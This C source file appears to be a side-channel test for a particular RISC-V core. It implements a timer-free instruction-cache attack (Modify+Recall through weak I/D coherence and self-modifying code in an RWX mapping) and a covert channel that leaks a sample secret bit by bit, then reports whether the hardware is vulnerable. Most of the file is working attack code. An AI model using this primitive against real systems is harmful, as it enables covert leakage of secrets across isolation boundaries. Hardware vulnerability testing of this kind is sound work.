/**
 * sca-ghostcache: timer-free, counter-free I-cache attack via weak coherence.
 *
 * Faithful implementation of the GhostCache Modify+Recall primitive
 * (Jin et al., CCS 2025): on RISC-V/ARM with weak L1 I/D coherence, a store
 * that modifies a cached code line does NOT invalidate the stale L1I copy
 * (FENCE.I is required).  Whether a subsequent call executes the STALE or the
 * NEW instruction reveals, purely functionally (no timer/counter), whether the
 * L1I line was evicted by a victim.
 *
 *   Call -> Modify -> (victim evicts) -> Recall
 *
 * Coherence point: L1I refills read the L2 (l1i_bus in rapt_l1i.sv), and the
 * L1D is write-back with targeted coherence (rapt_memory.sv).  A modify store
 * therefore lands in the L1D and does NOT reach the L2 until the dirty line is
 * written back; FENCE.I triggers that writeback drain (cmu_bcast.fence_i) and
 * also invalidates the L1I.  To keep the stale L1I copy while making the NEW
 * instruction visible to a later refill, the modify is written back to the L2
 * by evicting its L1D line with congruent data loads (no FENCE.I, so the L1I is
 * untouched).  Only then does an L1I eviction make the recall return NEW.
 *
 * Geometry (default-w4-l2): both L1I and L1D are 16 KiB, 4-way, 64 sets, 64 B
 * line; L1I index is fetch_pc[11:6] (rapt_l1i.sv) and L1D index addr[11:6], so a
 * 4 KiB stride is congruent for both.  Replacement is NRU (RAPT_CACHE_LRU=0,
 * rapt_cache_nru.sv), not true LRU, so a ways-sized fill evicts only
 * probabilistically; GC_CONG congruent accesses drive the eviction to ~1.
 *
 * Part 1 validates the primitive: after Modify (no fence.i) a recall returns
 * the stale value (I$ hit); after evicting the congruent I$ set a recall
 * returns the new value (refetched from L2).  Part 2 builds a multi-bit covert
 * channel: each secret bit is sent by evicting (1) or not (0) the target I$
 * set, and received by observing stale vs new on recall.  The secret string is
 * reconstructed bit-by-bit without any timing measurement.
 */
#include "bench.h"

#if defined(__linux__)
#include <sys/mman.h>

#ifndef SECURITY_SECRET_LEN
#define SECURITY_SECRET_LEN 8
#endif

#define GC_OLD 0x11
#define GC_NEW 0x22
#define GC_SET_STRIDE 4096 /* L1I/L1D index [11:6]; 4 KiB keeps the same set */
#define GC_CONG 16         /* congruent helpers: > ways for NRU eviction to ~1 */

static const char secret_str[] = "The Magic Words are Squeamish Ossifrage.";

/* RV64/RV32: addi a0,x0,imm = (imm<<20)|0x513 ; ret = 0x00008067 */
static inline uint32_t gc_li_a0(uint32_t imm) {
  return (imm << 20) | 0x513u;
}
#define GC_RET 0x00008067u

static uint32_t *gc_region;
static size_t gc_region_bytes;

static inline uint32_t *gc_func(int slot) {
  return gc_region + (slot * GC_SET_STRIDE) / 4;
}

static void gc_write_func(int slot, uint32_t val) {
  volatile uint32_t *f = gc_func(slot);
  f[0] = gc_li_a0(val);
  f[1] = GC_RET;
}

static inline int gc_call(int slot) {
  int (*fn)(void) = (int (*)(void))gc_func(slot);
  return fn();
}

/* Evict slot 0's L1I set by calling GC_CONG congruent functions (NRU-robust). */
static void gc_evict_i_set0(void) {
  for (int w = 1; w <= GC_CONG; w++)
    gc_call(w);
}

/* Write slot 0's dirty L1D line back to the L2 by loading GC_CONG congruent
 * data lines (same L1D set).  Data loads fill the L1D only, leaving the stale
 * L1I copy intact (weak coherence, no fence.i).  After this the L2 holds the
 * modified instruction, so a later L1I refill returns it. */
static void gc_writeback_d_slot0(void) {
  for (int w = 1; w <= GC_CONG; w++) {
    volatile uint32_t *f = gc_func(w);
    (void)f[0];
    (void)f[1];
  }
  sc_fence();
}

/* Establish the stale OLD copy in the L1I with OLD also resident in the L2. */
static void gc_reset_old(void) {
  gc_write_func(0, GC_OLD);
  gc_writeback_d_slot0(); /* L2 = OLD */
  sc_fence_i();           /* invalidate L1I */
  gc_call(0);             /* L1I refills OLD from L2 */
}

int main(void) {
  if (sc_time_selfcheck("sca-ghostcache") != 0)
    return 1;
  gc_region_bytes = (GC_CONG + 1) * GC_SET_STRIDE;
  gc_region = mmap(NULL, gc_region_bytes, PROT_READ | PROT_WRITE | PROT_EXEC,
                   MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
  if (gc_region == MAP_FAILED) {
    printf("SCRESULT sca-ghostcache ERROR reason=mmap\n");
    return 1;
  }
  for (int w = 0; w <= GC_CONG; w++)
    gc_write_func(w, 0);
  sc_fence_i();

  /* Part 1: validate Modify+Recall (weak coherence + timer-free eviction). */
  gc_reset_old();             /* L1I = OLD, L2 = OLD */
  gc_write_func(0, GC_NEW);   /* Modify: L1D now NEW, no fence.i */
  gc_writeback_d_slot0();     /* write NEW back to L2; L1I still OLD */
  int recall_stale = gc_call(0); /* Recall: stale OLD if weak coherence */
  gc_evict_i_set0();          /* victim evicts the congruent L1I set */
  int recall_evicted = gc_call(0); /* Recall: NEW if evicted & refetched */

  int weak_coherence = (recall_stale == GC_OLD);
  int eviction_observable = (recall_evicted == GC_NEW);
  printf("[sca-ghostcache] Modify+Recall: recall_stale=0x%02x (want 0x%02x) "
         "recall_evicted=0x%02x (want 0x%02x)\n",
         recall_stale, GC_OLD, recall_evicted, GC_NEW);
  printf("[sca-ghostcache] weak_coherence=%d eviction_observable=%d\n",
         weak_coherence, eviction_observable);

  /* Part 2: multi-bit covert channel.  Each bit: reset stale OLD, modify to
   * NEW (written back to L2), sender evicts (bit=1) or not (bit=0), receiver
   * recalls. */
  uint8_t recovered[SECURITY_SECRET_LEN];
  int matched = 0;
  if (weak_coherence && eviction_observable) {
    for (int i = 0; i < SECURITY_SECRET_LEN; i++) {
      uint8_t byte = 0;
      for (int b = 0; b < 8; b++) {
        int bit = (secret_str[i] >> b) & 1;
        gc_reset_old();          /* L1I = OLD, L2 = OLD */
        gc_write_func(0, GC_NEW);
        gc_writeback_d_slot0();  /* L2 = NEW, L1I = OLD */
        if (bit)
          gc_evict_i_set0();     /* sender: evict => bit 1 */
        int r = gc_call(0);      /* receiver: NEW=1, OLD=0 */
        int rbit = (r == GC_NEW) ? 1 : 0;
        byte |= (uint8_t)(rbit << b);
      }
      recovered[i] = byte;
      matched += (byte == (uint8_t)secret_str[i]);
    }
  }
  int multibit_ok = weak_coherence && eviction_observable &&
                    matched >= (SECURITY_SECRET_LEN + 1) / 2;

  printf("SCRESULT sca-ghostcache %s weak=%d evict_obs=%d rounds=1\n",
         (weak_coherence && eviction_observable) ? "VULNERABLE"
                                                 : "NOT_VULNERABLE",
         weak_coherence, eviction_observable);
  printf("SCRESULT sca-ghostcache-multibit %s leaked=%d/%d rounds=1\n",
         multibit_ok ? "VULNERABLE" : "NOT_VULNERABLE", matched,
         SECURITY_SECRET_LEN);
  printf("[sca-ghostcache] recovered %d/%d bytes: ", matched, SECURITY_SECRET_LEN);
  for (int i = 0; i < SECURITY_SECRET_LEN; i++)
    putchar((recovered[i] > 31 && recovered[i] < 127) ? recovered[i] : '?');
  putchar('\n');
  if (weak_coherence && eviction_observable)
    printf("[sca-ghostcache] VULNERABLE: timer-free I-cache Modify+Recall works\n");
  else
    printf("[sca-ghostcache] NOT VULNERABLE: strong coherence or no eviction "
           "signal\n");
  munmap(gc_region, gc_region_bytes);
  return 0;
}
#else
int main(void) {
  if (sc_time_selfcheck("sca-ghostcache") != 0)
    return 1;
  printf("SCRESULT sca-ghostcache SKIP reason=linux-only-mmap\n");
  printf("[sca-ghostcache] SKIP: needs RWX mmap (Linux only)\n");
  return 0;
}
#endif